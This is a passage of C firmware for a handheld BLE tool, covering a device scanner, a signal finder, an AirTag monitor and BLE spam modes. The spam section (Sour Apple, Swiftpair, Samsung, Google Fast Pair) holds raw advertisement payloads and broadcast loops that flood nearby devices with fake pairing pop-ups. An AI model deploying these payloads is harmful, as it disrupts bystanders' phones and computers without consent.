            ble_view_idx = (ble_view_idx == 0u) ? ble_count - 1u :
                           ble_view_idx - 1u;
            ble_name_detector_draw(title, confidence);
        } else if (button_status.event[BUTTON_DOWN_KP_ID] ==
                   BUTTON_EVENT_CLICK) {
            ble_view_idx = (ble_view_idx + 1u) % ble_count;
            ble_name_detector_draw(title, confidence);
        }
    }
}

static void ble_airtag_monitor_draw(const ble_raw_scan_result_t *scan,
                                    uint32_t seen,
                                    bool scan_ok,
                                    bool scanning,
                                    bool cancelling)
{
    char line[28];

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, "AirTag Monitor");
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    snprintf(line, sizeof(line), "Possible ads seen:%lu",
             (unsigned long)seen);
    u8g2_DrawStr(&m1_u8g2, 2, 22, line);
    if (cancelling) {
        u8g2_DrawStr(&m1_u8g2, 2, 34, "Cancelling scan...");
    } else if (scanning) {
        u8g2_DrawStr(&m1_u8g2, 2, 34, "Scanning BLE...");
    } else if (!scan_ok) {
        u8g2_DrawStr(&m1_u8g2, 2, 34, "Scan failed; retrying");
    } else if (scan->matches > 0u) {
        snprintf(line, sizeof(line), "This scan:%u",
                 (unsigned)scan->matches);
        u8g2_DrawStr(&m1_u8g2, 2, 33, line);
        u8g2_DrawStr(&m1_u8g2, 2, 43, scan->first_addr);
        snprintf(line, sizeof(line), "RSSI:%d dBm", scan->first_rssi);
        u8g2_DrawStr(&m1_u8g2, 2, 53, line);
    } else {
        u8g2_DrawStr(&m1_u8g2, 2, 38, "No matching ad this scan");
    }
    u8g2_DrawStr(&m1_u8g2, 2, 62, "BACK to stop");
    m1_u8g2_nextpage();
}


/*============================================================================*/
/**
  * @brief BLE scan: scan for devices and display results
  */
/*============================================================================*/
void bluetooth_scan(void)
{
    S_M1_Buttons_Status this_button_status;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    uint16_t list_count;

    ble_ensure_esp32_ready();

    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    m1_u8g2_firstpage();
    u8g2_DrawStr(&m1_u8g2, 6, 15, "Scanning BLE...");
    u8g2_DrawXBMP(&m1_u8g2, M1_LCD_DISPLAY_WIDTH / 2 - 18 / 2,
        M1_LCD_DISPLAY_HEIGHT / 2 - 2, 18, 32, hourglass_18x32);
    m1_u8g2_nextpage();

    list_count = ble_do_scan();

    if (list_count == 0)
    {
        m1_u8g2_firstpage();
        u8g2_DrawStr(&m1_u8g2, 6, 15, "BLE Scan");
        u8g2_DrawXBMP(&m1_u8g2, M1_LCD_DISPLAY_WIDTH / 2 - 32 / 2,
            M1_LCD_DISPLAY_HEIGHT / 2 - 2, 32, 32, wifi_error_32x32);
        u8g2_DrawStr(&m1_u8g2, 6, 15 + M1_GUI_ROW_SPACING + M1_GUI_FONT_HEIGHT,
            "No devices found!");
        m1_u8g2_nextpage();
    }
    else
    {
        ble_view_idx = 1;
        ble_list_print(true);
    }

    while (1)
    {
        ret = xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY);
        if (ret == pdTRUE)
        {
            if (q_item.q_evt_type == Q_EVENT_KEYPAD)
            {
                ret = xQueueReceive(button_events_q_hdl, &this_button_status, 0);

                if (this_button_status.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
                {
                    ble_list_free();
                    xQueueReset(main_q_hdl);
                    break;
                }
                else if (this_button_status.event[BUTTON_UP_KP_ID] == BUTTON_EVENT_CLICK)
                {
                    if (list_count)
                        ble_list_print(true);
                }
                else if (this_button_status.event[BUTTON_DOWN_KP_ID] == BUTTON_EVENT_CLICK)
                {
                    if (list_count)
                        ble_list_print(false);
                }
                else if (this_button_status.event[BUTTON_OK_KP_ID] == BUTTON_EVENT_CLICK)
                {
                    ;
                }
            }
        }
    }
}

static void ble_signal_finder_draw_selection(void)
{
    char line[25];
    ble_dev_t *device = &ble_list[ble_view_idx];

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, "Signal Finder");
    snprintf(line, sizeof(line), "%u/%u",
             (unsigned)ble_view_idx + 1u, (unsigned)ble_count);
    u8g2_DrawStr(&m1_u8g2, M1_LCD_DISPLAY_WIDTH - 6 * M1_GUI_FONT_WIDTH,
                 10, line);
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 23, device->name[0] ? device->name : "(no name)");
    u8g2_DrawStr(&m1_u8g2, 2, 33, device->addr_str);
    snprintf(line, sizeof(line), "RSSI: %d dBm", device->rssi);
    u8g2_DrawStr(&m1_u8g2, 2, 43, line);
    u8g2_DrawStr(&m1_u8g2, 2, 50, "UP/DOWN to select");
    m1_button_bar_draw(NULL, NULL, ok_circle_8x8, "Track", NULL, NULL);
    m1_u8g2_nextpage();
}

static void ble_signal_finder_draw_tracking(const char *name, const char *addr,
                                             bool seen, int8_t rssi,
                                             const char *status)
{
    char line[32];

    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 10, "Signal Finder");
    u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 23, name[0] ? name : "(no name)");
    u8g2_DrawStr(&m1_u8g2, 2, 33, addr);
    u8g2_DrawStr(&m1_u8g2, 2, 42, seen ? "Device in range" : "Not seen this scan");
    if (seen)
    {
        snprintf(line, sizeof(line), "RSSI:%d dBm  Signal:%u/4",
                 rssi, (unsigned)ble_signal_finder_strength(rssi));
        u8g2_DrawStr(&m1_u8g2, 2, 51, line);
    }
    else
    {
        u8g2_DrawStr(&m1_u8g2, 2, 51, "RSSI: --");
    }
    u8g2_DrawStr(&m1_u8g2, 2, 62, status);
    m1_u8g2_nextpage();
}

typedef enum {
    BLE_TRACKING_INITIAL_SCAN,
    BLE_TRACKING_SELECT_DEVICE,
    BLE_TRACKING_SIGNAL,
    BLE_TRACKING_AIRTAG,
    BLE_TRACKING_NO_RESULTS,
} ble_tracking_phase_t;

typedef struct {
    bool is_airtag;
    bool scan_in_progress;
    volatile bool cancel_requested;
    bool scan_ok;
    bool target_seen;
    uint16_t scan_count;
    uint32_t seen_count;
    TickType_t next_scan_tick;
    ble_tracking_phase_t phase;
    uint8_t target_addr[6];
    uint8_t target_addr_type;
    char target_name[30];
    char target_addr_str[18];
    int8_t target_rssi;
    ble_raw_scan_result_t raw_scan;
} ble_tracking_scene_t;

static void ble_tracking_scan_task(void *arg)
{
    ble_tracking_scene_t *scene = (ble_tracking_scene_t *)arg;

    if (scene->is_airtag) {
        scene->scan_ok = ble_raw_scan_collect(
            BLE_RAW_AIRTAG, &scene->raw_scan, &scene->cancel_requested);
    } else {
        scene->scan_count =
            ble_do_scan_cancelable(&scene->cancel_requested);
        scene->scan_ok = scene->scan_count > 0u;
    }

    S_M1_Main_Q_t event = {0};
    event.q_evt_type = Q_EVENT_BLE_SCAN_COMPLETE;
    (void)xQueueSend(main_q_hdl, &event, portMAX_DELAY);
    vTaskDelete(NULL);
}

static bool ble_tracking_start_scan(ble_tracking_scene_t *scene)
{
    scene->scan_count = 0u;
    scene->scan_ok = false;
    scene->cancel_requested = false;
    scene->scan_in_progress = true;

    if (xTaskCreate(ble_tracking_scan_task, "ble_tracking_scan",
                    M1_TASK_STACK_SIZE_1024, scene,
                    TASK_PRIORITY_RUNONCE_TASK_HANDLER, NULL) != pdPASS) {
        scene->scan_in_progress = false;
        return false;
    }
    return true;
}

static void ble_tracking_draw_status(const char *title, const char *status)
{
    m1_u8g2_firstpage();
    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 15, title);
    u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
    u8g2_DrawStr(&m1_u8g2, 2, 32, status);
    u8g2_DrawStr(&m1_u8g2, 2, 62, "BACK to stop");
    m1_u8g2_nextpage();
}

static bool ble_tracking_scene_enter(M1SceneApp *app, bool is_airtag)
{
    ble_tracking_scene_t *scene =
        (ble_tracking_scene_t *)calloc(1u, sizeof(*scene));
    if (!scene)
        return false;

    scene->is_airtag = is_airtag;
    scene->phase = is_airtag ? BLE_TRACKING_AIRTAG :
                               BLE_TRACKING_INITIAL_SCAN;
    app->user_data = scene;
    if (!ble_tracking_start_scan(scene)) {
        scene->phase = is_airtag ? BLE_TRACKING_AIRTAG :
                                   BLE_TRACKING_NO_RESULTS;
        scene->next_scan_tick = xTaskGetTickCount() + pdMS_TO_TICKS(1000u);
    }
    app->need_redraw = true;
    return true;
}

static void ble_tracking_scan_complete(M1SceneApp *app,
                                       ble_tracking_scene_t *scene)
{
    scene->scan_in_progress = false;
    if (scene->cancel_requested) {
        m1_scene_pop(app);
        return;
    }

    if (scene->is_airtag) {
        if (scene->scan_ok) {
            if (UINT32_MAX - scene->seen_count < scene->raw_scan.matches)
                scene->seen_count = UINT32_MAX;
            else
                scene->seen_count += scene->raw_scan.matches;
        }
        scene->next_scan_tick = xTaskGetTickCount() + pdMS_TO_TICKS(100u);
    } else if (scene->phase == BLE_TRACKING_INITIAL_SCAN) {
        if (scene->scan_ok) {
            scene->phase = BLE_TRACKING_SELECT_DEVICE;
            ble_view_idx = 0u;
        } else {
            scene->phase = BLE_TRACKING_NO_RESULTS;
            ble_list_free();
        }
    } else {
        scene->target_seen = false;
        for (uint16_t i = 0u; i < ble_count; i++) {
            if (ble_signal_finder_matches(
                    scene->target_addr, scene->target_addr_type,
                    ble_list[i].addr, ble_list[i].addr_type)) {
                scene->target_rssi = ble_list[i].rssi;
                scene->target_seen = true;
                break;
            }
        }
        ble_list_free();
        scene->next_scan_tick = xTaskGetTickCount() + pdMS_TO_TICKS(1000u);
    }
    app->need_redraw = true;
}

bool bluetooth_signal_finder_scene_enter(M1SceneApp *app)
{
    return ble_tracking_scene_enter(app, false);
}

static bool ble_tracking_scene_event(M1SceneApp *app, M1SceneEvent event,
                                     bool is_airtag)
{
    ble_tracking_scene_t *scene = (ble_tracking_scene_t *)app->user_data;
    if (!scene || scene->is_airtag != is_airtag)
        return false;

    if (event == M1SceneEventBack) {
        if (scene->scan_in_progress) {
            scene->cancel_requested = true;
            app->need_redraw = true;
        } else {
            m1_scene_pop(app);
        }
        return true;
    }

    if (event == M1SceneEventBleScanComplete) {
        ble_tracking_scan_complete(app, scene);
        return true;
    }

    if (event == M1SceneEventNone &&
        ble_scan_state_should_start(
            is_airtag || scene->phase == BLE_TRACKING_SIGNAL,
            scene->scan_in_progress,
            scene->cancel_requested,
            (int32_t)(xTaskGetTickCount() - scene->next_scan_tick) >= 0)) {
        if (!ble_tracking_start_scan(scene))
            scene->next_scan_tick =
                xTaskGetTickCount() + pdMS_TO_TICKS(1000u);
        app->need_redraw = true;
        return true;
    }

    if (is_airtag || scene->phase != BLE_TRACKING_SELECT_DEVICE)
        return false;

    if (event == M1SceneEventUp) {
        ble_view_idx = (ble_view_idx == 0u) ? ble_count - 1u :
                                              ble_view_idx - 1u;
        app->need_redraw = true;
    } else if (event == M1SceneEventDown) {
        ble_view_idx = (ble_view_idx + 1u) % ble_count;
        app->need_redraw = true;
    } else if (event == M1SceneEventOk) {
        ble_dev_t *device = &ble_list[ble_view_idx];
        memcpy(scene->target_addr, device->addr, sizeof(scene->target_addr));
        scene->target_addr_type = device->addr_type;
        snprintf(scene->target_name, sizeof(scene->target_name), "%s",
                 device->name);
        snprintf(scene->target_addr_str, sizeof(scene->target_addr_str), "%s",
                 device->addr_str);
        scene->target_rssi = device->rssi;
        scene->target_seen = true;
        ble_list_free();
        scene->phase = BLE_TRACKING_SIGNAL;
        scene->next_scan_tick = xTaskGetTickCount() + pdMS_TO_TICKS(1000u);
        app->need_redraw = true;
    }
    return true;
}

bool bluetooth_signal_finder_scene_event(M1SceneApp *app, M1SceneEvent event)
{
    return ble_tracking_scene_event(app, event, false);
}

void bluetooth_signal_finder_scene_exit(M1SceneApp *app)
{
    ble_tracking_scene_t *scene = (ble_tracking_scene_t *)app->user_data;
    if (scene) {
        ble_list_free();
        free(scene);
        app->user_data = NULL;
    }
}

void bluetooth_signal_finder_scene_draw(M1SceneApp *app)
{
    ble_tracking_scene_t *scene = (ble_tracking_scene_t *)app->user_data;
    if (!scene)
        return;

    if (scene->phase == BLE_TRACKING_INITIAL_SCAN) {
        ble_tracking_draw_status(
            "Signal Finder",
            scene->cancel_requested ? "Cancelling scan..." :
                                      "Scanning BLE devices...");
    } else if (scene->phase == BLE_TRACKING_SELECT_DEVICE) {
        ble_signal_finder_draw_selection();
    } else if (scene->phase == BLE_TRACKING_SIGNAL) {
        const char *status = scene->cancel_requested ? "Cancelling scan..." :
                             scene->scan_in_progress ? "Scanning BLE..." :
                                                       "BACK to stop";
        ble_signal_finder_draw_tracking(
            scene->target_name, scene->target_addr_str, scene->target_seen,
            scene->target_rssi, status);
    } else {
        ble_tracking_draw_status("Signal Finder", "No BLE devices found");
    }
}

bool ble_monitor_airtag_scene_enter(M1SceneApp *app)
{
    if (ble_detector_current_route(true, true) != BLE_DETECTOR_ROUTE_RAW) {
        ble_show_pending("AirTag Monitor", "Raw ads unavailable",
                         "Requires binary SPI");
        return false;
    }
    return ble_tracking_scene_enter(app, true);
}

bool ble_monitor_airtag_scene_event(M1SceneApp *app, M1SceneEvent event)
{
    return ble_tracking_scene_event(app, event, true);
}

void ble_monitor_airtag_scene_exit(M1SceneApp *app)
{
    bluetooth_signal_finder_scene_exit(app);
}

void ble_monitor_airtag_scene_draw(M1SceneApp *app)
{
    ble_tracking_scene_t *scene = (ble_tracking_scene_t *)app->user_data;
    if (!scene)
        return;
    ble_airtag_monitor_draw(
        &scene->raw_scan, scene->seen_count, scene->scan_ok,
        scene->scan_in_progress, scene->cancel_requested);
}


/*============================================================================*/
/**
  * @brief BLE advertise using binary SPI protocol
  */
/*============================================================================*/
void bluetooth_advertise(void)
{
    S_M1_Buttons_Status this_button_status;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    m1_cmd_t cmd;
    m1_resp_t resp;
    int spi_ret;
    bool use_rpc = (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC);
    bool started = false;

    ble_ensure_esp32_ready();

    u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
    m1_u8g2_firstpage();
    u8g2_DrawStr(&m1_u8g2, 6, 15, "BLE Advertise");
    u8g2_DrawXBMP(&m1_u8g2, M1_LCD_DISPLAY_WIDTH / 2 - 18 / 2,
        M1_LCD_DISPLAY_HEIGHT / 2 - 2, 18, 32, hourglass_18x32);
    m1_u8g2_nextpage();

    const char *adv_name = ble_adv_name_get();

    if (use_rpc)
    {
        if (m1_esp32_rpc_ble_adv_start(adv_name) == M1_ESP32_RPC_OK)
            started = true;
    }
    else
    {
        /* Send BLE_ADV_START with the configured device name. */
        memset(&cmd, 0, sizeof(cmd));
        cmd.magic = M1_CMD_MAGIC;
        cmd.cmd_id = CMD_BLE_ADV_START;
        uint8_t name_len = (uint8_t)strlen(adv_name);
        if (name_len > BLE_ADV_NAME_MAX) name_len = BLE_ADV_NAME_MAX;
        memcpy(cmd.payload, adv_name, name_len);
        cmd.payload_len = name_len;

        spi_ret = m1_esp32_send_cmd(&cmd, &resp, BLE_CMD_TIMEOUT_MS);
        if (spi_ret == 0 && resp.status == RESP_OK)
            started = true;
    }

    m1_u8g2_firstpage();
    u8g2_DrawStr(&m1_u8g2, 6, 15, "BLE Advertise");

    if (started)
    {
        u8g2_DrawStr(&m1_u8g2, 6, 28, "Broadcasting as:");
        u8g2_DrawStr(&m1_u8g2, 6, 40, adv_name);
    }
    else
    {
        u8g2_DrawXBMP(&m1_u8g2, M1_LCD_DISPLAY_WIDTH / 2 - 32 / 2,
            M1_LCD_DISPLAY_HEIGHT / 2 - 2, 32, 32, wifi_error_32x32);
        u8g2_DrawStr(&m1_u8g2, 6, 15 + M1_GUI_ROW_SPACING + M1_GUI_FONT_HEIGHT,
            "Failed to start!");
    }
    m1_u8g2_nextpage();

    if (!started)
        return;

    while (1)
    {
        ret = xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY);
        if (ret == pdTRUE)
        {
            if (q_item.q_evt_type == Q_EVENT_KEYPAD)
            {
                ret = xQueueReceive(button_events_q_hdl, &this_button_status, 0);

                if (this_button_status.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
                {
                    if (use_rpc)
                        (void)m1_esp32_rpc_ble_adv_stop();
                    else
                        m1_esp32_simple_cmd(CMD_BLE_ADV_STOP, &resp, BLE_CMD_TIMEOUT_MS);
                    xQueueReset(main_q_hdl);
                    break;
                }
            }
        }
    }
}


/*============================================================================*/
/*  AT spam running loop — ESP32 runs autonomously, STM32 shows status       */
/*============================================================================*/

/**
 * @brief  Show a running screen while the ESP32 runs BLE spam autonomously
 *         via AT+M1BLESPAM.  BACK button sends AT+M1BLESPAM=0 to stop.
 * @param  title  Screen title (e.g. "BLE SPAM" or "SOUR APPLE")
 * @param  mode_name  Mode description (e.g. "All", "Apple", etc.)
 */
static void ble_spam_at_run(const char *title, const char *mode_name)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    char ln[26];
    uint32_t start_tick = HAL_GetTick();

    while (1)
    {
        uint32_t elapsed = (HAL_GetTick() - start_tick) / 1000;

        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 2, 10, title);
        u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);

        u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
        uint8_t y = 22;

        u8g2_DrawStr(&m1_u8g2, 2, y, "Spam active (ESP32)"); y += 9;

        snprintf(ln, sizeof(ln), "Mode: %s", mode_name);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

        snprintf(ln, sizeof(ln), "Time: %lus", elapsed);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln);

        m1_u8g2_nextpage();

        ret = xQueueReceive(main_q_hdl, &q_item, pdMS_TO_TICKS(200));
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                ble_spam_at_cmd(BLE_SPAM_AT_STOP);
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }
}

/**
 * @brief  Start AT-based spam with a given mode, show running screen,
 *         and stop on BACK.
 * @param  title       Screen title
 * @param  mode_name   Human-readable mode name
 * @param  at_mode     AT mode bitmask (1=Apple, 2=Google, 4=Microsoft, 7=All)
 */
static void ble_spam_at_delegate(const char *title, const char *mode_name,
                                 uint8_t at_mode)
{
    ble_ensure_esp32_ready();

    if (!ble_spam_at_cmd(at_mode))
    {
        ble_show_pending(title, "AT+M1BLESPAM failed", "Check ESP32 firmware");
        return;
    }

    ble_spam_at_run(title, mode_name);
}


/*============================================================================*/
/*  BLE raw adv helper — send raw bytes, show running screen, cycle payloads */
/*============================================================================*/

static void ble_raw_adv_send(const uint8_t *data, uint8_t len)
{
    m1_cmd_t cmd;
    m1_resp_t resp;
    memset(&cmd, 0, sizeof(cmd));
    cmd.magic = M1_CMD_MAGIC;
    cmd.cmd_id = CMD_BLE_ADV_RAW;
    if (len > 31) len = 31;
    memcpy(cmd.payload, data, len);
    cmd.payload_len = len;
    m1_esp32_send_cmd(&cmd, &resp, BLE_CMD_TIMEOUT_MS);
}

/*============================================================================*/
/**
  * @brief  Run an RPC BLE spam mode until user presses BACK.
  * @param  title  Screen title string.
  * @param  mode   BLE_SPAM_START mode byte (BLE_SPAM_RPC_*).
  */
/*============================================================================*/
static void ble_spam_rpc_run(const char *title, uint8_t mode)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    char ln[26];
    uint32_t start_tick = HAL_GetTick();
    uint32_t elapsed_prev = UINT32_MAX;

    if (m1_esp32_rpc_ble_spam_start(mode) != M1_ESP32_RPC_OK)
    {
        m1_message_box(&m1_u8g2, title, "Start failed", NULL, " OK ");
        return;
    }

    while (1)
    {
        uint32_t elapsed = (HAL_GetTick() - start_tick) / 1000u;
        if (elapsed != elapsed_prev)
        {
            elapsed_prev = elapsed;
            m1_u8g2_firstpage();
            u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
            u8g2_DrawStr(&m1_u8g2, 2, 10, title);
            u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);
            u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
            snprintf(ln, sizeof(ln), "Time: %lus", elapsed);
            u8g2_DrawStr(&m1_u8g2, 2, 24, ln);
            m1_button_bar_draw(NULL, NULL, NULL, "Stop", NULL, NULL);
            m1_u8g2_nextpage();
        }

        ret = xQueueReceive(main_q_hdl, &q_item, pdMS_TO_TICKS(200));
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }
    (void)m1_esp32_rpc_ble_spam_stop();
}

static void ble_spam_run_loop(const char *title,
    const uint8_t payloads[][31], const uint8_t *lengths, uint8_t count)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    m1_resp_t resp;
    char ln[26];
    uint32_t start_tick = HAL_GetTick();
    uint8_t idx = 0;
    uint32_t pkt_count = 0;

    while (1)
    {
        ble_raw_adv_send(payloads[idx], lengths[idx]);
        idx = (idx + 1) % count;
        pkt_count++;

        uint32_t elapsed = (HAL_GetTick() - start_tick) / 1000;

        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 2, 10, title);
        u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);

        u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
        uint8_t y = 22;

        snprintf(ln, sizeof(ln), "Packets: %lu", pkt_count);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

        snprintf(ln, sizeof(ln), "Payloads: %d", count);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

        snprintf(ln, sizeof(ln), "Time: %lus", elapsed);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln);

        m1_u8g2_nextpage();

        ret = xQueueReceive(main_q_hdl, &q_item, pdMS_TO_TICKS(100));
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                m1_esp32_simple_cmd(CMD_BLE_ADV_STOP, &resp, BLE_CMD_TIMEOUT_MS);
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }
}


/*============================================================================*/
/*  Sour Apple — iOS BLE proximity notifications                             */
/*============================================================================*/

static const uint8_t sour_apple_payloads[][31] = {
    { 0x02, 0x01, 0x06, 0x11, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC1,
      0x01, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00 },
    { 0x02, 0x01, 0x06, 0x11, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC1,
      0x06, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00 },
    { 0x02, 0x01, 0x06, 0x11, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC1,
      0x20, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00 },
    { 0x02, 0x01, 0x06, 0x11, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0xC1,
      0x0B, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00 },
};
static const uint8_t sour_apple_lens[] = { 20, 20, 20, 20 };

void ble_spam_sour_apple(void)
{
    if (ble_use_at_path())
    {
        ble_spam_at_delegate("SOUR APPLE", "Apple", BLE_SPAM_AT_APPLE);
        return;
    }
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
    {
        ble_spam_rpc_run("SOUR APPLE", BLE_SPAM_RPC_APPLE);
        return;
    }
    ble_ensure_esp32_ready();
    ble_spam_run_loop("SOUR APPLE",
        sour_apple_payloads, sour_apple_lens, 4);
}


/*============================================================================*/
/*  Swiftpair — Windows BLE pairing notifications                            */
/*============================================================================*/

static const uint8_t swiftpair_payloads[][31] = {
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0xFF, 0x06, 0x00, 0x03, 0x80, 0x00 },
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0xFF, 0x06, 0x00, 0x03, 0x80, 0x01 },
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0xFF, 0x06, 0x00, 0x03, 0x80, 0x02 },
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0xFF, 0x06, 0x00, 0x03, 0x80, 0x03 },
};
static const uint8_t swiftpair_lens[] = { 14, 14, 14, 14 };

void ble_spam_swiftpair(void)
{
    if (ble_use_at_path())
    {
        ble_spam_at_delegate("SWIFTPAIR", "Microsoft", BLE_SPAM_AT_MICROSOFT);
        return;
    }
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
    {
        ble_spam_rpc_run("SWIFTPAIR", 0x03u);
        return;
    }
    ble_ensure_esp32_ready();
    ble_spam_run_loop("SWIFTPAIR",
        swiftpair_payloads, swiftpair_lens, 4);
}


/*============================================================================*/
/*  Samsung BLE — Galaxy device pairing notifications                        */
/*============================================================================*/

static const uint8_t samsung_payloads[][31] = {
    { 0x02, 0x01, 0x06, 0x1B, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x01,
      0x02, 0xA0, 0x01, 0x50, 0xAA, 0x00, 0x00, 0x00, 0x00, 0x11,
      0x06, 0xEE, 0x7D, 0x21, 0x13, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01 },
    { 0x02, 0x01, 0x06, 0x1B, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x01,
      0x02, 0xA0, 0x02, 0x50, 0xAA, 0x00, 0x00, 0x00, 0x00, 0x11,
      0x06, 0xEE, 0x7D, 0x21, 0x13, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02 },
    { 0x02, 0x01, 0x06, 0x1B, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x01,
      0x02, 0xA0, 0x03, 0x50, 0xAA, 0x00, 0x00, 0x00, 0x00, 0x11,
      0x06, 0xEE, 0x7D, 0x21, 0x13, 0x00, 0x00, 0x00, 0x00, 0x00, 0x03 },
    { 0x02, 0x01, 0x06, 0x1B, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x01,
      0x02, 0xA0, 0x04, 0x50, 0xAA, 0x00, 0x00, 0x00, 0x00, 0x11,
      0x06, 0xEE, 0x7D, 0x21, 0x13, 0x00, 0x00, 0x00, 0x00, 0x00, 0x04 },
};
static const uint8_t samsung_lens[] = { 31, 31, 31, 31 };

void ble_spam_samsung(void)
{
    if (ble_use_at_path())
    {
        /* dag T-800 AT spam does not have a Samsung-specific mode;
         * fall through to binary SPI if SiN360, or use All for AT */
        ble_spam_at_delegate("SAMSUNG BLE", "All", BLE_SPAM_AT_ALL);
        return;
    }
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
    {
        ble_spam_rpc_run("SAMSUNG BLE", 0x02u);
        return;
    }
    ble_ensure_esp32_ready();
    ble_spam_run_loop("SAMSUNG BLE",
        samsung_payloads, samsung_lens, 4);
}


/*============================================================================*/
/*  Google Fast Pair — Android device pairing notifications                  */
/*============================================================================*/

static const uint8_t google_fastpair_payloads[][31] = {
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0x16, 0x2C, 0xFE, 0xCD, 0x82, 0x1C },
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0x16, 0x2C, 0xFE, 0xD9, 0x46, 0x3C },
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0x16, 0x2C, 0xFE, 0xF0, 0x00, 0x02 },
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0x16, 0x2C, 0xFE, 0x72, 0xFB, 0x00 },
    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0x16, 0x2C, 0xFE, 0xA7, 0xA6, 0xB8 },
